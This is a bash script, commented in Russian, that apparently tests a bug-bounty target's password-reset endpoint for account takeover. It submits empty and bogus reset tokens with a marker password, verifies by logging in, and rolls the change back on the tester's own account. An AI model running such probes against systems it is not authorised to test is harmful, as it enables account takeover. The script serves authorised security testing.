#!/usr/bin/env bash
# ato_reset_probe.sh — Шаг 5.1: ATO через токен сброса пароля (главный тест).
#
# Гипотеза: шаг 2 сброса (token+password) не валидирует token -> сброс любого аккаунта.
# Предыдущий вывод «шаг 2 недостижим» был получен ДО того, как пароль ACC2 стал валидным,
# и на запросах с неверным email. Проверяем заново на валидном своём аккаунте.
#
# Порядок (каждый шаг проверяем фактическим логином):
#   0. контроль: логин текущим паролем           -> должен быть 200
#   1. token=<пусто>  + password=<маркер>        -> что ответит?
#   2. token=<мусор>  + password=<маркер>        -> что ответит?
#   3. проверка: логин маркером                  -> 200 = ATO подтверждён
#   4. откат: логин старым паролем / update-password / сброс через forgot-password
#   5. финальная проверка: старый пароль работает
#
# Маркер пароля: Zz9!xQ7 (невалидный по политике, легко отличить).
# Если маркер применится — это и есть доказательство ATO.
#
# Usage: bash _tools/ato_reset_probe.sh   (читать ./.ai-out/ato_reset.log)
set -u
cd "$(dirname "$0")/.." || exit 1
. _tools/envload.sh

H_BB="X-Bug-Bounty: Al_x_Pv"
API="https://myreviews.dev/v1"
EM="$MR_ACC2_EMAIL"
PW="$MR_ACC2_PASSWORD"
T2="$MR_ACC2_JWT"
MK="Zz9!xQ7"
BOGUS="aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"
PAUSE=2.0

login() { # login <label> <password> -> печатает код
  local label="$1" pass="$2" code
  code=$(curl -s -m 40 -g -X POST -H "$H_BB" -H 'Content-Type: application/json' \
    -d "{\"LoginForm\":{\"email\":\"$EM\",\"password\":\"$pass\"}}" \
    "$API/user/login" -o /tmp/at_l.json -w '%{http_code}')
  printf '    login %-22s http=%-4s %s\n' "$label" "$code" "$(head -c 90 /tmp/at_l.json | tr -d '\n')"
  sleep $PAUSE
  echo "$code"
}

echo "=== ATO RESET PROBE $(date -Is) ==="
echo "email: $EM | маркер: $MK"

echo
echo "### 0. Контроль: текущий пароль работает?"
login "old (из .env)" "$PW"

echo
echo "### 1. Шаг 2 сброса: ПУСТОЙ токен + маркер"
printf -- '--- %-44s ' "R1 ?email&token=&password=MK"
curl -s -m 40 -g -X POST -H "$H_BB" -H 'Content-Length: 0' \
  "$API/user/forgot-password?email=$EM&token=&password=Zz9%21xQ7" -o /tmp/at_r1.json -w 'http=%{http_code}\n'
printf '    %s\n' "$(head -c 300 /tmp/at_r1.json)"
sleep $PAUSE

echo
echo "### 2. Шаг 2 сброса: МУСОРНЫЙ токен + маркер"
printf -- '--- %-44s ' "R2 ?email&token=bogus&password=MK"
curl -s -m 40 -g -X POST -H "$H_BB" -H 'Content-Length: 0' \
  "$API/user/forgot-password?email=$EM&token=$BOGUS&password=Zz9%21xQ7" -o /tmp/at_r2.json -w 'http=%{http_code}\n'
printf '    %s\n' "$(head -c 300 /tmp/at_r2.json)"
sleep $PAUSE

echo
echo "### 3. ПРОВЕРКА: маркер применился?"
login "marker $MK" "$MK"

echo
echo "### 4. Откат (если нужен)"
echo "   4a. update-password по JWT: old -> old"
curl -s -m 40 -g -X POST -H "Authorization: Bearer $T2" -H "$H_BB" \
  -F "UpdatePasswordForm[old_password]=$PW" \
  -F "UpdatePasswordForm[password]=$PW" \
  -F "UpdatePasswordForm[password_confirm]=$PW" \
  "$API/user/update-password" -o /tmp/at_up.json -w 'http=%{http_code}\n'
printf '    %s\n' "$(head -c 200 /tmp/at_up.json)"
sleep $PAUSE

echo "   4b. если старый пароль не работает — логинимся маркером и меняем обратно"
code=$(curl -s -m 40 -g -X POST -H "$H_BB" -H 'Content-Type: application/json' \
  -d "{\"LoginForm\":{\"email\":\"$EM\",\"password\":\"$MK\"}}" "$API/user/login" -o /tmp/at_l2.json -w '%{http_code}')
echo "    login marker http=$code"
if [ "$code" = "200" ]; then
  NEWJWT=$(python3 -c "import json;d=json.load(open('/tmp/at_l2.json'));print((d.get('data') or {}).get('jwt') or '')" 2>/dev/null)
  if [ -n "$NEWJWT" ]; then
    echo "    меняем пароль обратно через свежий JWT маркера"
    curl -s -m 40 -g -X POST -H "Authorization: Bearer $NEWJWT" -H "$H_BB" \
      -F "UpdatePasswordForm[old_password]=$MK" \
      -F "UpdatePasswordForm[password]=$PW" \
      -F "UpdatePasswordForm[password_confirm]=$PW" \
      "$API/user/update-password" -o /tmp/at_up2.json -w '    http=%{http_code}\n'
    printf '    %s\n' "$(head -c 200 /tmp/at_up2.json)"
  fi
fi
sleep $PAUSE

echo
echo "### 5. Финальная проверка"
login "old (из .env)" "$PW"
login "marker $MK" "$MK"

echo
echo "=== END ==="
echo "ATO подтверждён, если R1/R2 = 200 с сообщением об успешной смене И логин маркером работает."
echo "Если R1/R2 = «Письмо с инструкциями отправлено» -> шаг 2 недостижим, ATO нет."